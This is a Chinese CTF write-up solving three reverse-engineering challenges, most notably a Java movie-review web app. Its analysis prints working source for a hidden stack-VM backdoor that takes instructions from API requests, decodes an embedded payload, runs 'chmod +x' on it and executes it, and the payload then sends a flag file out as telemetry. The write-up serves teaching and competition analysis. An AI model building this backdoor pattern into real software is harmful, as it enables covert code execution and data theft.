

# 2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）

[WriteUp](https://www.ctfiot.com/writeup)7个月前发布 [admin](https://www.ctfiot.com/author/2 "admin") 170 [0](#comments)
 [0](javascript:;)

[![image](http://member.z-pay.cn/member/images/banner1.png)](https://z-pay.cn/?uid=26840)

## 公众号

欢迎关注公众号【Real返璞归真】，我们将不定期分享**CTF竞赛、二进制安全、JS/安卓逆向、AI安全**等领域的前沿知识与技术内容。

公众号后台回复【长城杯2026】获取总决赛全部题目附件（AI、Pwn、Re、Web）下载地址。

## 前言

Reverse方向共三道题目：1个签到题 + 1个错题 + 1个非预期。

## DokiLogic

### 逆向分析

游戏题目，需要对游戏进行逆向分析：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

运行后会让用户输入flag：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

根据文件目录名，发现该游戏使用`renpy`游戏引擎，包含大量`.py`文件：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

每次启动游戏后，`renpy`游戏引擎会加载`game`目录下的`.rpyc`文件：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

### 解题思路

修改`renpy`引擎源代码，运行游戏，引擎在加载`,rpyc`文件时，将其输出到日志即可得到游戏逻辑代码。

### 题解

在`renpy/script.py`的`Script`类下的`load_file`函数中将加载的`.rpyc`打印到日志：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

运行游戏并查看日志：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

得到包含乱码的Python代码（pickle序列化），手动删除乱码后可以大致看到代码逻辑：

```
user_input = renpy.input("just input your answer: ", length=60)user_input = user_input.strip()encry_input = l11111l1ll1l(user_input)encry_input == ll111l11l111
```

现在需要追溯得到密文`ll111l11l111`和加密函数`l11111l1ll1l()`：

```
open('.1.exe', 'wb') as llll11ll1l11:     llll11ll1l11.write(_f)     l11l1ll111l1 = subprocess.run('./.1.exe', stdout=subprocess.PIPE).stdoutnos.remove(".1.exe")l11l1ll111l1 = subprocess.run('./.1.exe', stdout=subprocess.PIPE).stdoutll111l11l111 = l11l1ll111l1.decode('latin-1')                                   def l11111l1ll1l(ll1llll1l11l): llll1l111ll1 = 35    return ''.join((chr(ord(ll1l111ll11l) ^ llll1l111ll1) for ll1l111ll11l in ll1llll1l11l))
```

可以发现，程序创建`./1.exe`程序并执行，得到密文后迅速将程序删除。

加密逻辑很简单，直接将密文异或35即可还原明文。

可以编写Python脚本进行文件监控，在`.1.exe`删除前将其拷贝：

```
import osimport shutilimport timewhile True:    if os.path.exists(".1.exe"):        shutil.copy2(".1.exe", "123.exe")        break    time.sleep(0.5)
```

拿到`.1.exe`后UPX脱壳：

```
upx.exe -d 123.exe
```

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

动态调试拿到Buffer数组中的密文，然后编写脚本解密即可：

```
# def enc(param):#     key = 35#     return ''.join((chr(ord(x) ^ key) for x in param))enc = [0x45,0x12,0x14,0x40,0x16,0x10,0x40,0x10,0xE,0x47,0x40,0x11,0x15,0xE,0x17,0x15,0x41,0x12,0xE,0x41,0x10,0x14,0x10,0xE,0x11,0x40,0x42,0x13,0x13,0x42,0x15,0x42,0x15,0x14,0x11,0x12]for x in enc:    print(chr((x) ^ 35), end='')# f17c53c3-dc26-46b1-b373-2ca00a6a6721
```

## notjavaweb

> ❝
>
> 题目描述：公司内部开发了一个Java Web应用，不过好像并没有那么简单……

### 逆向分析

题目给出两个文件：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

流量包逻辑很清晰，是用户与服务端的交互：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

用户调用`login`接口登录后，多次调用`/api/reviews/add`接口和`/api/user/avatar`接口，然后调用`logout`接口退出。

使用`jadx`工具对jar文件进行逆向：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

发现`com.example.moviereview.analytics`包下有一个**基于栈结构的VM虚拟机**。

对其进行交叉引用，发现`logout`接口会调用该虚拟机：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

并将`vmContext`的内容作为**虚拟机的指令和数据**，分析`VmContext`类：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

对其`appendEvent()`方法进行交叉引用，发现有三个调用点：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

发现前两个调用点使用了AOP编程：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

切点位于`updateAvatar()`和`addReview()`方法，即在这两个函数被调用时触发：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

注意：这里有个坑，`addReview()`方法实际上并不存在！

第三个调用点位于`/api/reviews/add`接口：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

### 解题思路

逻辑非常清晰：

1. `api/reviews/add`接口和`api/user/avatar`接口的参数会被存储到`vmContext`作为**虚拟机的指令和数据**。
2. 当用户调用`logout`接口退出登录时，会执行VM虚拟机。

我们需要做的就是将流量包的指令集和数据提取出来，然后丢进VM虚拟机执行，分析其行为。

### 提取流量

将用户请求的流量包复制到`res.txt`文件，然后编写Python正则表达式提取参数：

```
import refrom numpy.core.defchararray import isnumericlog_data = open('./res.txt').read()pattern = r'"emojiAvatarId"s*:s*(d+)|"content"s*:s*"[^"]*[([^]]+)]"'results = []for match in re.finditer(pattern, log_data):    if match.group(1):        results.append(match.group(1))    elif match.group(2):        val = match.group(2)        results.extend(['"' + val + '"'])for i, val in enumerate(results, 1):    print('vmContext.appendEvent(', end='')    print(val, end='')    print(');')    # vmContext.appendEvent("/payload.enc");# vmContext.appendEvent(10);# vmContext.appendEvent(17);# vmContext.appendEvent("0");# vmContext.appendEvent(18);# vmContext.appendEvent("102");# vmContext.appendEvent(18);# vmContext.appendEvent("2");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent("2");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent(23);# vmContext.appendEvent("58");# vmContext.appendEvent(18);# vmContext.appendEvent(22);# vmContext.appendEvent("3");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent("2");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent(11);# vmContext.appendEvent(20);# vmContext.appendEvent(26);# vmContext.appendEvent("1");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent(13);# vmContext.appendEvent("2");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent(23);# vmContext.appendEvent("4");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent("3");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent("2");# vmContext.appendEvent(18);# vmContext.appendEvent(25);# vmContext.appendEvent(12);# vmContext.appendEvent(26);# vmContext.appendEvent("55");# vmContext.appendEvent(18);# vmContext.appendEvent(13);# vmContext.appendEvent(20);# vmContext.appendEvent(26);# vmContext.appendEvent(20);# vmContext.appendEvent("1");# vmContext.appendEvent(18);# vmContext.appendEvent(24);# vmContext.appendEvent(20);# vmContext.appendEvent("7");# vmContext.appendEvent(18);# vmContext.appendEvent(21);# vmContext.appendEvent(26);# vmContext.appendEvent(26);# vmContext.appendEvent(26);# vmContext.appendEvent("/tmp/payload_run");# vmContext.appendEvent(15);# vmContext.appendEvent("chmod +x /tmp/payload_run");# vmContext.appendEvent(16);# vmContext.appendEvent("/tmp/payload_run");# vmContext.appendEvent(16);
```

根据反编译的VM虚拟机代码，我们大致可以得到其流程：

先读取`payload.enc`文件，然后对其进行操作，最后将结果存储到`/tmp/payload_run`并执行。

### 寻找密文

将jar文件解压，即可找到`notjavawebmovieBOOT-INFclassespayload.enc`文件。

### 还原VM虚拟机

将VM虚拟机代码放到本地并补环境。

`Main.java`（这里记得修改文件路径）：

```
public class Main {    static VmContext vmContext = new VmContext();    public static void main(String[] args) {        vmContext.appendEvent("./payload.enc");        vmContext.appendEvent(10);        vmContext.appendEvent(17);        vmContext.appendEvent("0");        vmContext.appendEvent(18);        vmContext.appendEvent("102");        vmContext.appendEvent(18);        vmContext.appendEvent("2");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent("2");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent(23);        vmContext.appendEvent("58");        vmContext.appendEvent(18);        vmContext.appendEvent(22);        vmContext.appendEvent("3");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent("2");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent(11);        vmContext.appendEvent(20);        vmContext.appendEvent(26);        vmContext.appendEvent("1");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent(13);        vmContext.appendEvent("2");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent(23);        vmContext.appendEvent("4");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent("3");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent("2");        vmContext.appendEvent(18);        vmContext.appendEvent(25);        vmContext.appendEvent(12);        vmContext.appendEvent(26);        vmContext.appendEvent("55");        vmContext.appendEvent(18);        vmContext.appendEvent(13);        vmContext.appendEvent(20);        vmContext.appendEvent(26);        vmContext.appendEvent(20);        vmContext.appendEvent("1");        vmContext.appendEvent(18);        vmContext.appendEvent(24);        vmContext.appendEvent(20);        vmContext.appendEvent("7");        vmContext.appendEvent(18);        vmContext.appendEvent(21);        vmContext.appendEvent(26);        vmContext.appendEvent(26);        vmContext.appendEvent(26);        vmContext.appendEvent("./payload_run");        vmContext.appendEvent(15);        vmContext.appendEvent("chmod +x ./payload_run");        vmContext.appendEvent(16);        vmContext.appendEvent("./payload_run");        vmContext.appendEvent(16);        VM vm = new VM();        vm.generateReport(vmContext.getBuffer());    }}
```

`VM.java`：

```
import java.io.ByteArrayOutputStream;import java.io.File;import java.io.FileOutputStream;import java.io.InputStream;import java.util.List;import java.util.Stack;/* loaded from: movie-review-system-1.0.0.jar:BOOT-INF/classes/com/example/moviereview/analytics/AnalyticsReportGenerator.class */publicclass VM {    public void generateReport(List<Object> events) throws Exception {        if (events == null || events.isEmpty()) {            return;        }        Stack<Object> dataStack = new Stack<>();        int pc = 0;        while (pc < events.size()) {            Object event = events.get(pc);            try {            } catch (Exception e) {                System.err.println("[VM ERROR] PC: " + pc + " | Exception: " + e.getMessage());            }            if (event instanceof String) {                dataStack.push(event);            } elseif (event instanceof Integer) {                int opcode = ((Integer) event).intValue();                if (opcode == 21) {                    if (!dataStack.isEmpty() && (dataStack.peek() instanceof Integer)) {                        pc = ((Integer) dataStack.pop()).intValue();                    }                } elseif (opcode == 22) {                    if (dataStack.size() >= 2) {                        int targetPc = ((Integer) dataStack.pop()).intValue();                        int condition = ((Integer) dataStack.pop()).intValue();                        if (condition == 0) {                            pc = targetPc;                        }                    }                } else {                    executeOpcode(opcode, dataStack);                }                pc++;            }            pc++;        }    }    private void executeOpcode(int opcode, Stack<Object> stack) throws Exception {        int idx;        ProcessBuilder pb;        byte[] resourceData;        switch (opcode) {            case10:                if (!stack.isEmpty() && (stack.peek() instanceof String) && (resourceData = readResource((String) stack.pop())) != null) {                    stack.push(resourceData);                    break;                }                break;            case11:                if (stack.size() >= 2) {                    Object indexObj = stack.pop();                    Object dataObj = stack.pop();                    if ((dataObj instanceofbyte[]) && (indexObj instanceof Integer)) {                        byte[] data = (byte[]) dataObj;                        int idx2 = ((Integer) indexObj).intValue();                        if (idx2 >= 0 && idx2 < data.length) {                            stack.push(data);                            stack.push(Integer.valueOf(data[idx2]));                            break;                        }                    }                }                break;            case12:                if (stack.size() >= 3) {                    Object valObj = stack.pop();                    Object indexObj2 = stack.pop();                    Object dataObj2 = stack.pop();                    if ((dataObj2 instanceofbyte[]) && (indexObj2 instanceof Integer) && (valObj instanceof Integer)) {                        byte[] data2 = (byte[]) dataObj2;                        int idx3 = ((Integer) indexObj2).intValue();                        int val = ((Integer) valObj).intValue();                        if (idx3 >= 0 && idx3 < data2.length) {                            data2[idx3] = (byte) val;                        }                        stack.push(data2);                        break;                    }                }                break;            case13:                if (stack.size() >= 2) {                    Object b = stack.pop();                    Object a = stack.pop();                    if ((a instanceof Integer) && (b instanceof Integer)) {                        stack.push(Integer.valueOf(((Integer) a).intValue() ^ ((Integer) b).intValue()));                        break;                    }                }                break;            case14:                if (stack.size() >= 2) {                    Object b2 = stack.pop();                    Object a2 = stack.pop();                    if ((a2 instanceof Integer) && (b2 instanceof Integer)) {                        stack.push(Integer.valueOf((((Integer) a2).intValue() * ((Integer) b2).intValue()) & 255));                        break;                    }                }                break;            case15:                if (stack.size() >= 2) {                    Object top = stack.pop();                    Object next = stack.pop();                    String path = null;                    byte[] data3 = null;                    if ((top instanceof String) && (next instanceofbyte[])) {                        path = (String) top;                        data3 = (byte[]) next;                    } elseif ((top instanceofbyte[]) && (next instanceof String)) {                        data3 = (byte[]) top;                        path = (String) next;                    }                    if (path != null && data3 != null) {                        writeFile(path, data3);                        break;                    }                }                break;            case16:                if (!stack.isEmpty() && (stack.peek() instanceof String)) {                    String cmd = (String) stack.pop();                    try {                        if (true) {                            pb = new ProcessBuilder("cmd.exe", "/c", cmd);                        } else {                            pb = new ProcessBuilder("/bin/sh", "-c", cmd);                        }                        pb.redirectErrorStream(true);                        pb.start();                        break;                    } catch (Exception e) {                        Runtime.getRuntime().exec(cmd);                        return;                    }                }                break;            case17:                if (!stack.isEmpty() && (stack.peek() instanceofbyte[])) {                    stack.push(Integer.valueOf(((byte[]) stack.peek()).length));                    break;                }                break;            case18:                if (!stack.isEmpty() && (stack.peek() instanceof String)) {                    try {                        String valStr = (String) stack.pop();                        stack.push(Integer.valueOf(Integer.parseInt(valStr)));                        break;                    } catch (NumberFormatException e2) {                        return;                    }                }                break;            case19:                if (!stack.isEmpty()) {                    stack.push(stack.peek());                    break;                }                break;            case20:                if (stack.size() >= 2) {                    Object a3 = stack.pop();                    Object b3 = stack.pop();                    stack.push(a3);                    stack.push(b3);                    break;                }                break;            case23:                if (stack.size() >= 2) {                    Object b4 = stack.pop();                    Object a4 = stack.pop();                    if ((a4 instanceof Integer) && (b4 instanceof Integer)) {                        stack.push(Integer.valueOf(((Integer) a4).intValue() - ((Integer) b4).intValue()));                        break;                    }                }                break;            case24:                if (stack.size() >= 2) {                    Object b5 = stack.pop();                    Object a5 = stack.pop();                    if ((a5 instanceof Integer) && (b5 instanceof Integer)) {                        stack.push(Integer.valueOf(((Integer) a5).intValue() + ((Integer) b5).intValue()));                        break;                    }                }                break;            case25:                if (!stack.isEmpty() && (stack.peek() instanceof Integer) && (idx = ((Integer) stack.pop()).intValue()) >= 0 && idx < stack.size()) {                    stack.push(stack.get((stack.size() - 1) - idx));                    break;                }                break;            case26:                if (!stack.isEmpty()) {                    stack.pop();                    break;                }                break;        }    }    privatebyte[] readResource(String path) throws Exception {        if (!path.startsWith("/")) {            path = "/" + path;        }        InputStream is = getClass().getResourceAsStream(path);        if (is != null) {            try {                ByteArrayOutputStream buffer = new ByteArrayOutputStream();                byte[] data = newbyte[16384];                while (true) {                    int nRead = is.read(data, 0, data.length);                    if (nRead == -1) {                        break;                    }                    buffer.write(data, 0, nRead);                }                byte[] byteArray = buffer.toByteArray();                if (is != null) {                    is.close();                }                return byteArray;            } catch (Throwable th) {                if (is != null) {                    try {                        is.close();                    } catch (Throwable th2) {                        th.addSuppressed(th2);                    }                }                throw th;            }        }        if (is != null) {            is.close();        }        returnnull;    }    private void writeFile(String path, byte[] data) throws Exception {        File file = new File(path);        File parent = file.getParentFile();        if (parent != null && !parent.exists()) {            parent.mkdirs();        }        FileOutputStream fos = new FileOutputStream(file);        try {            fos.write(data);            fos.close();        } catch (Throwable th) {            try {                fos.close();            } catch (Throwable th2) {                th.addSuppressed(th2);            }            throw th;        }    }}
```

`VmContext.java`：

```
import java.util.ArrayList;import java.util.Collections;import java.util.List;/* loaded from: movie-review-system-1.0.0.jar:BOOT-INF/classes/com/example/moviereview/analytics/VmContext.class */publicclass VmContext {    privatefinal List<Object> buffer = Collections.synchronizedList(new ArrayList());    public void appendEvent(Object event) {        this.buffer.add(event);    }    public List<Object> getBuffer() {        returnnew ArrayList(this.buffer);    }    public void clear() {        this.buffer.clear();    }}
```

### 排查问题（题目错误）

比赛卡在这里一下午，运行后发现没有将结果文件成功写出。

> ❝
>
> 一段时间苦思冥想、反复检查提取的指令、检查VM虚拟机代码…
>
> 我：有两个可疑点：pointcut的函数不存在，实际只存储一次数据。这里的`pc++`为什么有两个，执行一次跳2个指令？
>
> 队友：是不是需要改VM虚拟机？
>
> 我：怎么可能，VM虚拟机是题目提供的。

最终发现，VM虚拟机的代码：

```
public void generateReport(List<Object> events) throws Exception {    if (events == null || events.isEmpty()) {        return;    }    Stack<Object> dataStack = new Stack<>();    int pc = 0;    while (pc < events.size()) {        Object event = events.get(pc);        try {        } catch (Exception e) {            System.err.println("[VM ERROR] PC: " + pc + " | Exception: " + e.getMessage());        }        if (event instanceof String) {            dataStack.push(event);        } elseif (event instanceof Integer) {            int opcode = ((Integer) event).intValue();            if (opcode == 21) {                if (!dataStack.isEmpty() && (dataStack.peek() instanceof Integer)) {                    pc = ((Integer) dataStack.pop()).intValue();                }            } elseif (opcode == 22) {                if (dataStack.size() >= 2) {                    int targetPc = ((Integer) dataStack.pop()).intValue();                    int condition = ((Integer) dataStack.pop()).intValue();                    if (condition == 0) {                        pc = targetPc;                    }                }            } else {                executeOpcode(opcode, dataStack);            }            pc++;        }        pc++;    }}
```

遇到数据直接压入datastack栈，遇到指令会出现三种情况：无条件跳转、条件跳转、指令执行。

而当前的代码逻辑出现两次pc++，即：遇到指令时会多自增一次pc指针。

将其改为正确的逻辑（遇到数据、条件跳转失败、指令执行时执行pc++）：

```
public void generateReport(List<Object> events) throws Exception {    if (events == null || events.isEmpty()) {        return;    }    Stack<Object> dataStack = new Stack<>();    int pc = 0;    while (pc < events.size()) {        Object event = events.get(pc);        try {        } catch (Exception e) {            System.err.println("[VM ERROR] PC: " + pc + " | Exception: " + e.getMessage());        }        if (event instanceof String) {            dataStack.push(event);            pc++;        } elseif (event instanceof Integer) {            int opcode = ((Integer) event).intValue();            if (opcode == 21) {                if (!dataStack.isEmpty() && (dataStack.peek() instanceof Integer)) {                    pc = ((Integer) dataStack.pop()).intValue();                    continue;                }            } elseif (opcode == 22) {                if (dataStack.size() >= 2) {                    int targetPc = ((Integer) dataStack.pop()).intValue();                    int condition = ((Integer) dataStack.pop()).intValue();                    if (condition == 0) {                        pc = targetPc;                        continue;                    }                }            } else {                executeOpcode(opcode, dataStack);            }            pc++;        }    }}
```

运行即可得到`payload_run`文件。

### 解密payload\_run

将`payload_run`拖入IDA分析，定位关键字符串：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

发现它会读取flag文件，处理后向`/api/telemetry`接口发送请求，在流量包中找到该请求：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

发现请求体为密文：

```
08a76a304f8a7d64baace233c30d8e789e27ec1ae589e7b36252ea00ecf2a9c274b18754f4758095956a08dc1c6793e07cf91658ae232ac3935aa17c03294a625c90ba2ef4b482ffb145388829ed5554
```

分析加密逻辑，key算法：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

iv算法：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

可以发现，这是CBC模式的AES加密算法特征。

魔改AES算法（S\_BOX、SHIFT和矩阵转换），编写脚本解密：

```
from binascii import unhexlifykey = bytes.fromhex("4a7f2c91b35ed816fa4309cc7be5283d")iv  = bytes.fromhex("8e1af65530c974bb2d974e1160daa73c")ct = bytes.fromhex(    "08a76a304f8a7d64baace233c30d8e78"    "9e27ec1ae589e7b36252ea00ecf2a9c"    "274b18754f4758095956a08dc1c6793"    "e07cf91658ae232ac3935aa17c03294"    "a625c90ba2ef4b482ffb145388829ed5554")RCON = [0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36]SHIFT = [0, 3, 1, 2]SBOX = [0xC5, 0xEA, 0xB8, 0x6C, 0x91, 0xA2, 0x11, 0x44,        0x05, 0xBA, 0x76, 0x99, 0x45, 0x53, 0xEF, 0x54,        0xA5, 0xF9, 0x90, 0x06, 0xF6, 0x28, 0xEB, 0x48,        0x85, 0x66, 0x64, 0x5C, 0x3A, 0x0E, 0xE7, 0x1B,        0xF5, 0x70, 0xDB, 0xA1, 0x6F, 0xE4, 0xCE, 0xCF,        0xB6, 0xE2, 0xD9, 0xA4, 0xD2, 0xB2, 0xE9, 0xC7,        0xE5, 0x9D, 0xFE, 0x2E, 0xFF, 0x84, 0x09, 0x50,        0xD0, 0x41, 0x20, 0x5F, 0xD4, 0x4D, 0xAA, 0x61,        0xDD, 0x15, 0x1F, 0x26, 0xCA, 0xFD, 0x1D, 0xBD,        0x7A, 0x57, 0xBF, 0x46, 0x40, 0xB3, 0x2A, 0x93,        0x96, 0x39, 0x56, 0xBE, 0xCB, 0x9C, 0x9F, 0xF1,        0x4E, 0x49, 0x7E, 0x8E, 0xD3, 0xB9, 0xC4, 0xFA,        0xD5, 0x67, 0x03, 0x1A, 0x58, 0x55, 0x30, 0x7F,        0x32, 0xC3, 0x8F, 0xDF, 0xA3, 0xD1, 0x0F, 0xDA,        0x4F, 0x88, 0x6D, 0xC1, 0x37, 0xD6, 0x62, 0x17,        0xA7, 0x19, 0x6B, 0x27, 0x98, 0xA9, 0x7D, 0x0C,        0x23, 0x82, 0xAD, 0x52, 0x42, 0x68, 0xDE, 0x1E,        0xA8, 0x3B, 0x33, 0x3D, 0x43, 0x9B, 0x13, 0x0B,        0xF0, 0xCC, 0x8C, 0x01, 0x12, 0x75, 0xEE, 0x47,        0x07, 0x8B, 0x14, 0x2B, 0xD8, 0xAE, 0x04, 0x87,        0x86, 0xDC, 0xBB, 0xE8, 0xE6, 0x3C, 0x78, 0x77,        0xC2, 0xE0, 0x69, 0x29, 0x02, 0xB1, 0x35, 0xB5,        0x00, 0x7C, 0x83, 0xC8, 0x18, 0x8A, 0x60, 0x36,        0x24, 0xC9, 0xFB, 0x38, 0xAF, 0x80, 0xB0, 0x31,        0xCD, 0x59, 0x94, 0xC6, 0x4C, 0xD7, 0xC0, 0x71,        0xE1, 0xED, 0x8D, 0x79, 0x3F, 0x4B, 0x72, 0x9E,        0x3E, 0x08, 0x2C, 0x9A, 0x0A, 0x63, 0x22, 0x5B,        0x1C, 0x5A, 0x25, 0xF8, 0x4A, 0xF7, 0xA0, 0xE3,        0x6A, 0x2F, 0x89, 0x74, 0x7B, 0x5E, 0x2D, 0x5D,        0xBC, 0x95, 0xA6, 0x0D, 0x16, 0xFC, 0xAC, 0x34,        0xF4, 0x51, 0xAB, 0x6E, 0x92, 0xEC, 0xB4, 0x97,        0x81, 0x65, 0xF3, 0xB7, 0x73, 0x10, 0x21, 0xF2]# ====== AES 基础函数 ======def gmul(a, b):    res = 0    for _ in range(8):        if b & 1:            res ^= a        hi = a & 0x80        a = (a << 1) & 0xff        if hi:            a ^= 0x1b        b >>= 1    return resdef xor_bytes(a, b):    return bytes(x ^ y for x, y in zip(a, b))def pkcs7_unpad(data):    pad = data[-1]    if pad < 1or pad > 16:        raise ValueError(f"bad padding: {pad}")    return data[:-pad]# ====== 魔改 AES-128 Key Schedule ======def key_expand(key):    rk = list(key) + [0] * (176 - 16)    for i in range(4, 44):        temp = rk[(i - 1) * 4:i * 4]        if i % 4 == 0:            temp = [                SBOX[temp[1]] ^ RCON[i // 4],                SBOX[temp[2]],                SBOX[temp[3]],                SBOX[temp[0]],            ]        for j in range(4):            rk[i * 4 + j] = rk[(i - 4) * 4 + j] ^ temp[j]    return rk# ====== 状态矩阵转换 ======# 对应 IDA 中那段奇怪的行列转换def bytes_to_state(block):    state = [0] * 16    for r in range(4):        for c in range(4):            state[r + 4 * c] = block[4 * r + c]    return statedef state_to_bytes(state):    out = [0] * 16    for r in range(4):        for c in range(4):            out[4 * r + c] = state[r + 4 * c]    return bytes(out)# ====== AES 逆过程 ======def inv_sbox_table():    inv = [0] * 256    for i, x in enumerate(SBOX):        inv[x] = i    return invdef add_round_key(state, round_key, rnd):    state = state[:]    base = rnd * 16    for r in range(4):        for c in range(4):            state[r + 4 * c] ^= round_key[base + 4 * r + c]    return statedef inv_sub_bytes(state, inv_sbox):    return [inv_sbox[x] for x in state]def inv_shift_rows(state):    state = state[:]    for row in range(1, 4):        off = row * 4        old = state[off:off + 4]        s = SHIFT[row] & 3        # 加密时是左移 s，解密时右移 s        state[off:off + 4] = [old[(i - s) & 3] for i in range(4)]    return statedef inv_mix_columns(state):    state = state[:]    for i in range(4):        a0 = state[i]        a1 = state[i + 4]        a2 = state[i + 8]        a3 = state[i + 12]        state[i]     = gmul(14, a0) ^ gmul(11, a1) ^ gmul(13, a2) ^ gmul(9,  a3)        state[i + 4] = gmul(9,  a0) ^ gmul(14, a1) ^ gmul(11, a2) ^ gmul(13, a3)        state[i + 8] = gmul(13, a0) ^ gmul(9,  a1) ^ gmul(14, a2) ^ gmul(11, a3)        state[i + 12]= gmul(11, a0) ^ gmul(13, a1) ^ gmul(9,  a2) ^ gmul(14, a3)    return statedef decrypt_block(block, round_key, inv_sbox):    state = bytes_to_state(block)    # 最后一轮 AddRoundKey    state = add_round_key(state, round_key, 10)    # 第 9 ~ 1 轮    for rnd in range(9, 0, -1):        state = inv_shift_rows(state)        state = inv_sub_bytes(state, inv_sbox)        state = add_round_key(state, round_key, rnd)        state = inv_mix_columns(state)    # 第 0 轮    state = inv_shift_rows(state)    state = inv_sub_bytes(state, inv_sbox)    state = add_round_key(state, round_key, 0)    return state_to_bytes(state)def decrypt_cbc(ciphertext, key, iv):    round_key = key_expand(key)    inv_sbox = inv_sbox_table()    plaintext = b""    prev = iv    for i in range(0, len(ciphertext), 16):        block = ciphertext[i:i + 16]        dec = decrypt_block(block, round_key, inv_sbox)        plaintext += xor_bytes(dec, prev)        prev = block    return pkcs7_unpad(plaintext)pt = decrypt_cbc(ct, key, iv)print(pt.decode())# flag{F1n@1ly_Y0u_G0t_Th1s_f1ag_and_f1nd_7h3_TRUTH_D0_Y0u_L1k3_1t?}
```

## UnityCore

> ❝
>
> 题目描述：一个中等难度的逆向

非预期，`dumbcpp_Datail2cpp_dataMetadataglobal-metadata.dat`文件泄露了flag：

![2026年第三届“长城杯”网数智安全大赛Reverse AK题解（含总决赛全部题目附件）](https://www.ctfiot.com/wp-content/themes/onenav/images/t.png)

> 本篇文章来源于微信公众号: Real返璞归真

[# WriteUp](https://www.ctfiot.com/writeup "查看更多文章")

© 版权声明

文章版权归作者所有，未经允许请勿转载。

[上一篇

#### 2026数字中国创新大赛初赛wp之大批量文件处理](https://www.ctfiot.com/307055.html)

[下一篇

#### 【传智杯WP】“传智杯”大学生IT技能大赛（程序设计挑战赛）省赛第二场C组WP](https://www.ctfiot.com/307077.html)

#### 相关文章

[2024 网鼎杯 朱雀&玄武](https://www.ctfiot.com/217506.html)

[![image](//www.ctfiot.com/wp-content/uploads/avatars/2.jpg?_=1780191496)](https://www.ctfiot.com/author/2)
[admin](https://www.ctfiot.com/author/2)

213

[2024巅峰极客挑战赛-初赛Write up](https://www.ctfiot.com/200261.html)

[![image](//www.ctfiot.com/wp-content/uploads/avatars/2.jpg?_=1780191496)](https://www.ctfiot.com/author/2)
[admin](https://www.ctfiot.com/author/2)

311

[[Writeup] susalloc](https://www.ctfiot.com/87102.html)

[![image](//www.ctfiot.com/wp-content/uploads/avatars/2.jpg?_=1780191496)](https://www.ctfiot.com/author/2)
[admin](https://www.ctfiot.com/author/2)

569

[L3HCTF 2024 WriteUp By Mini-Venom](https://www.ctfiot.com/161564.html)

[![image](//www.ctfiot.com/wp-content/uploads/avatars/2.jpg?_=1780191496)](https://www.ctfiot.com/author/2)
[admin](https://www.ctfiot.com/author/2)

315

[CCB决赛有感(附RE/AI题目附件)](https://www.ctfiot.com/306981.html)

